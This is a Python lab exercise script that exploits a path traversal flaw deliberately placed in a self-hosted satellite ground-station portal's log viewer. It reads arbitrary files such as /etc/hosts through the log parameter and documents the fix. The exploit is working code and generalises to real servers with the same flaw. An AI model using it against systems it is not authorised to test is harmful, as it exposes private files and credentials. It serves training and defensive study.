#!/usr/bin/env python3
"""Exercise 09 of the FlatSat attack set: the telemetry log viewer reads
files outside its log directory.

Lab exercise. It talks to the Ops Portal of a PWNSAT-C3 ground station you
are running yourself, on the loopback address, and it is useful for nothing
else: the flaw it demonstrates was put in that portal on purpose, and the
portal is off unless the station was started with PWNSAT_C3_OPS_PORTAL=1.

What it shows: backend/ops_portal/station.py joins the requested log name
onto the log directory and opens the result, with nothing normalising the
path or checking that it stayed inside. The viewer therefore reads any file
the station process can read.

The fix is in the README next to this file; the short version is that a
file picker should take a key and look it up in a fixed list, never take a
path from the request.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import sys
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"


def open_session(target: str, user: str, password: str):
    """Sign in to the portal the way the operator's browser does."""
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    with client.open(f"{target}/ops/login", form, timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    if "Sign-in failed" in body:
        sys.exit(f"[-] the portal refused {user}: check the account or the target")
    print(f"[*] signed in to the portal as {user}")
    return client


def read_log(client, target: str, name: str) -> str:
    query = urllib.parse.urlencode({"log": name})
    with client.open(f"{target}/ops/logs?{query}", timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    start = body.find("<pre>")
    end = body.find("</pre>")
    if start == -1 or end == -1:
        return ""
    import html

    return html.unescape(body[start + 5 : end])


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT,
                        help=f"your lab ground station (default {LAB_DEFAULT})")
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    parser.add_argument("--path", default="/etc/hosts",
                        help="file to read through the viewer (default /etc/hosts)")
    args = parser.parse_args()

    client = open_session(args.target, args.user, args.password)

    # The viewer's own behaviour first, so the comparison is visible: this
    # is what the page is for.
    seeded = read_log(client, args.target, "gateway.log")
    print(f"[*] gateway.log through the viewer: {len(seeded)} bytes (the intended use)")

    # The flaw: the same parameter, pointed somewhere else entirely.
    escaped = read_log(client, args.target, args.path)
    if not escaped:
        print(f"[-] {args.path} came back empty -- not readable by the station process?")
        return 1

    print(f"[+] {args.path} came back through the log viewer: {len(escaped)} bytes")
    print("--- first lines ---")
    for line in escaped.splitlines()[:5]:
        print(f"    {line}")
    print("--- end ---")
    print("[*] the log directory never constrained the path (station.py, logs()).")
    print("[*] mitigation: look the name up in a fixed list, or resolve the path")
    print("    and refuse anything that is not inside the log directory.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
